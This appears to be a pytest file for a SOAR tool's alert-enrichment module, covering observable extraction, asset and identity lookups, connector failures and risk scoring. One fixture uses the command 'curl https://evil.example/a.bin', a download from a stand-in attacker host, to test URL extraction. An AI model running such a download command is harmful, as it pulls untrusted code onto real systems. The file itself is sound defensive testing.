from soar import enrichment
from soar.models import Alert, Asset, Identity, Observable, Severity


def test_extract_observables_includes_raw_command_line():
    alert = Alert("r", "t", Severity.P3_MEDIUM,
                  raw={"CommandLine": "curl https://evil.example/a.bin"})
    types = {o.type for o in enrichment.extract_observables(alert)}
    assert "url" in types


def test_asset_context_degrades_gracefully_without_siem():
    asset = enrichment.asset_context({}, "H1")
    assert asset.hostname == "H1" and asset.tier == "unknown"


def test_asset_context_reads_from_siem(connectors):
    asset = enrichment.asset_context(connectors, "DC-01")
    assert asset.is_tier0 and asset.criticality == "critical"


def test_identity_context_reads_service_account_flag(connectors):
    identity = enrichment.identity_context(connectors, "svc-backup")
    assert identity.service_account and identity.privileged


def test_enrichment_survives_a_broken_connector():
    class Broken:
        def asset(self, hostname):
            raise RuntimeError("down")

    asset = enrichment.asset_context({"siem": Broken()}, "H1")
    assert asset.tier == "unknown"


def test_score_rewards_low_prevalence_and_correlation():
    low = enrichment.score({"prevalence": {"available": True, "host_count": 1},
                            "correlated": {"alerts": [1, 2]}})
    high = enrichment.score({"prevalence": {"available": True, "host_count": 900},
                             "correlated": {"alerts": []}})
    assert low > high


def test_score_discounts_an_approved_change():
    with_change = enrichment.score({
        "correlated": {"alerts": [1, 2, 3]},
        "change_record": {"changes": [{"id": "CHG-1"}]}})
    without_change = enrichment.score({"correlated": {"alerts": [1, 2, 3]}})
    assert with_change < without_change


def test_score_is_bounded():
    value = enrichment.score({
        "reputation": {"results": {"malicious": True}},
        "prevalence": {"available": True, "host_count": 1},
        "correlated": {"alerts": list(range(20))},
        "asset": Asset("DC-01", tier="tier0"),
        "identity": Identity("adm", privileged=True)})
    assert 0 <= value <= 100
